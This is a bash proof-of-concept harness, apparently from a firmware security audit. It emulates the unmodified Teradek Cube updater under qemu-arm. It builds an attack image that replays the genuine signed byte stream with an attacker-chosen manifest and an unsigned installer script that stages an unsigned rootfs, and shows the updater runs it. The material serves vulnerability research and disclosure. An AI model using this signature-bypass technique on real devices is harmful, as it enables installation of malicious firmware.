#!/bin/bash
# B14-04 PoC, Level 2 (qemu-arm user mode), step 1: build the three update images (real SquashFS .bin files) and
# the jail in which the UNMODIFIED vendor /sbin/fw_upgrade is executed.
#   usage: jail_build.sh <work>          scratch directory, e.g. <report_dir>/_work (nothing else is written)
# Needs squashfs-tools (unsquashfs, mksquashfs), Go and /usr/bin/qemu-arm.  Next: jail_run.sh <work> <image>
set -euo pipefail
export PATH=$HOME/.conda/envs/iotverify/bin:$HOME/.local/go/bin:$PATH
W="$1"; L="$W/l2"; P="$L/payload"; J="$L/jail"
FW=/home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_14/teradek/Teradek_Cube_firmware_v7.3.14r29337.bin
S="$(cd "$(dirname "$0")" && pwd)"

rm -rf "$L"; mkdir -p "$L/images" "$L/build" "$P" "$J/emu/bin" "$J/emu/images" "$J/emu/mnt" "$J/emu/chk"

echo "## firmware: $FW"
echo "## sha256:   $(sha256sum "$FW" | cut -d" " -f1)"
unsquashfs -q -d "$P" "$FW" >/dev/null

echo "## rootfs: tar -xzf nand-rootfs.tgz (device nodes cannot be created unprivileged; /dev is bind-mounted instead)"
tar -xzf "$P/nand-rootfs.tgz" -C "$J" 2>"$L/build_tar.err" || true
echo "## tar warnings: $(wc -l < "$L/build_tar.err") line(s): $(sort -u "$L/build_tar.err" | cut -c1-110 | head -3 | tr '\n' '|')"

/bin/cp -f "$FW" "$L/images/official.bin"

# --- attacker re-laid-out image: genuine signed byte stream + genuine signature + attacker-chosen manifest ---
rm -rf "$L/build/attack"; mkdir -p "$L/build/attack"
( cd "$P" && cat $(cat signature.lst) ) > "$L/build/attack/signed.bin"
printf "./signed.bin\n" > "$L/build/attack/signature.lst"
/bin/cp -f "$P/signature.bin" "$L/build/attack/signature.bin"
head -c 4096 /dev/zero | tr "\0" "A" > "$L/build/attack/nand-rootfs.tgz"
cat >| "$L/build/attack/install" <<"INS"
#!/bin/sh
# B14-04 PoC: attacker-supplied installer. It is NOT covered by the vendor signature: signature.lst in this
# image names ./signed.bin only (the genuine signed byte stream of the official release, replayed).
echo "ATTACKER install: executed by the vendor updater as $(id), cwd=$(pwd), argv=[$*]"
echo "ATTACKER install: files in the mounted image: $(ls | tr '\n' ' ')"
mkdir -p /data/upgrade
cp -a ./nand-rootfs.tgz /data/upgrade/
echo "ATTACKER install: unsigned nand-rootfs.tgz staged in /data/upgrade, the directory the recovery initrd flashes from"
echo "PWNED-B14-04: vendor upgrade_execute() ran the unsigned install"
exit 0
INS
chmod 755 "$L/build/attack/install"

# --- control: official layout, one file that signature.lst lists is modified ---
rm -rf "$L/build/tampered"; /bin/cp -a "$P" "$L/build/tampered"
printf "\n# tampered\n" >> "$L/build/tampered/install"

for n in attack tampered; do
  # fixed timestamps / root ownership: the image bytes only depend on the file contents (reproducible sha256)
  mksquashfs "$L/build/$n" "$L/images/$n.bin" -noappend -comp gzip -no-xattrs -all-root -mkfs-time 1497094738 -all-time 1497094738 >/dev/null
done

echo "## images (sha256 | size | name) and their extraction (host unsquashfs, the kernel SquashFS mount is shimmed):"
for n in official attack tampered; do
  unsquashfs -q -d "$J/emu/mnt/$n" "$L/images/$n.bin" >/dev/null
  sha256sum "$L/images/$n.bin" | cut -d" " -f1 > "$J/emu/mnt/$n.sha256"
  /bin/cp -f "$L/images/$n.bin" "$J/emu/images/$n.bin"
  echo "##   $(sha256sum "$L/images/$n.bin" | cut -c1-64)  $(stat -c %s "$L/images/$n.bin")  $n.bin  -> $(ls "$J/emu/mnt/$n" | wc -l) files: $(ls "$J/emu/mnt/$n" | tr '\n' ' ')"
done

# --- the only non-vendor files inside the jail: the emulator and the trampoline ---
/bin/cp -f /usr/bin/qemu-arm "$J/emu/qemu-arm"
( cd "$S" && CGO_ENABLED=0 GOCACHE="$W/.gocache" GOPATH="$W/.gopath" GOTOOLCHAIN=local go build -trimpath -ldflags "-s -w" -o "$J/emu/xh" xh.go )
chmod 755 "$J/emu/xh"

cat >| "$J/emu/case.sh" <<"CS"
#!/bin/sh
# Runs inside the jail under the vendor busybox sh (ARM, qemu-arm). $1 = image name (official|attack|tampered)
PATH=/sbin:/usr/sbin:/bin:/usr/bin; export PATH
img="$1"
echo "# guest identity: $(id)"
echo "# guest tools: /etc/VERSION=$(cat /etc/VERSION 2>/dev/null) | $(cat --help 2>&1 | head -1) | $(openssl version 2>/dev/null)"
echo "# /data/upgrade.status before: $(cat /data/upgrade.status)"
echo
echo "\$ openssl dgst -sha256 -r /emu/images/$img.bin"
openssl dgst -sha256 -r /emu/images/$img.bin 2>/dev/null
echo
echo "# device-side verification command line (upgrade.sh:233-234) on the mounted image, with the vendor tools"
echo "\$ mkdir -p /emu/chk && mount -o loop /emu/images/$img.bin /emu/chk && cd /emu/chk"
mkdir -p /emu/chk && mount -o loop /emu/images/$img.bin /emu/chk && cd /emu/chk
echo "\$ ls -l"
ls -l | awk 'NF>=9 && $NF!="." && $NF!=".." {print $5, $NF}'
echo "\$ cat signature.lst"
cat signature.lst
echo "\$ openssl dgst -sha256 -r signature.bin"
openssl dgst -sha256 -r signature.bin 2>/dev/null
echo "\$ openssl dgst -sha256 -r \$(cat signature.lst)"
openssl dgst -sha256 -r $(cat signature.lst) 2>/dev/null
echo "\$ cat \$(cat signature.lst) | openssl dgst -sha256 -r"
cat $(cat signature.lst) | openssl dgst -sha256 -r 2>/dev/null
echo "\$ cat \$(cat signature.lst) | openssl dgst -sha256 -signature signature.bin -verify /etc/fw_key.pem"
cat $(cat signature.lst) | openssl dgst -sha256 -signature signature.bin -verify /etc/fw_key.pem
echo "# openssl exit code: $?"
echo "\$ cd / && umount /emu/chk"
cd / && umount /emu/chk
echo
echo "# ================= the vendor updater, unmodified ================="
echo "\$ /sbin/fw_upgrade --quiet --http-status --lcd-status --no-setup --any-ver --no-reboot /emu/images/$img.bin"
/sbin/fw_upgrade --quiet --http-status --lcd-status --no-setup --any-ver --no-reboot /emu/images/$img.bin
echo "# fw_upgrade exit code: $?"
echo
echo "# /data/upgrade.status after: $(cat /data/upgrade.status)"
echo "# ---- /data/upgrade.log ----"
cat /data/upgrade.log
echo "# ---- /data/upgrade ----"
ls -la /data/upgrade 2>&1
for f in /data/upgrade/*; do [ -f "$f" ] && openssl dgst -sha256 -r "$f" 2>/dev/null | sed "s|/data/upgrade/||"; done
CS
chmod 755 "$J/emu/case.sh"

echo "## fronting vendor executables (symlink -> /emu/xh; the untouched file moves to /emu/real/<path>):"
python3 -I - "$J" <<'PY'
import os, sys
J = sys.argv[1]
busybox = os.path.join(J, "bin", "busybox")
DIRS = ("bin", "sbin", "usr/bin", "usr/sbin")
REAL = os.path.join(J, "emu", "real") + "/"
n_elf = n_app = 0
# pass 1: regular vendor ELF executables -> the untouched file moves to /emu/real/<path>
for d in DIRS:
    dd = os.path.join(J, d)
    for name in sorted(os.listdir(dd)):
        p = os.path.join(dd, name)
        if os.path.isfile(p) and not os.path.islink(p) and p != busybox:
            with open(p, "rb") as f:
                is_elf = f.read(4) == b"\x7fELF"
            if is_elf:
                real = REAL + d + "/" + name
                os.makedirs(os.path.dirname(real), exist_ok=True); os.rename(p, real)
                os.symlink("/emu/xh", p); n_elf += 1
# pass 2: symlinks -> busybox applets, or -> a vendor ELF executable moved in pass 1
for d in DIRS:
    dd = os.path.join(J, d)
    for name in sorted(os.listdir(dd)):
        p = os.path.join(dd, name)
        if not os.path.islink(p):
            continue
        t = os.path.realpath(p)
        if t == busybox:
            m = os.path.join(J, "emu", "busybox", d)
            os.makedirs(m, exist_ok=True); open(os.path.join(m, name), "w").close()
            os.unlink(p); os.symlink("/emu/xh", p); n_app += 1
        elif t.startswith(REAL):
            real = REAL + d + "/" + name
            os.makedirs(os.path.dirname(real), exist_ok=True); os.link(t, real)
            os.unlink(p); os.symlink("/emu/xh", p); n_elf += 1
print(f"##   fronted: {n_elf} vendor ELF executables (incl. symlinks to them), {n_app} busybox applet symlinks")
PY

echo "## jail: $(find "$J" -type f -o -type l | wc -l) files; xh: $(stat -c %s "$J/emu/xh") bytes; $(file -b "$J/emu/xh" | cut -c1-60)"
echo "## staged"
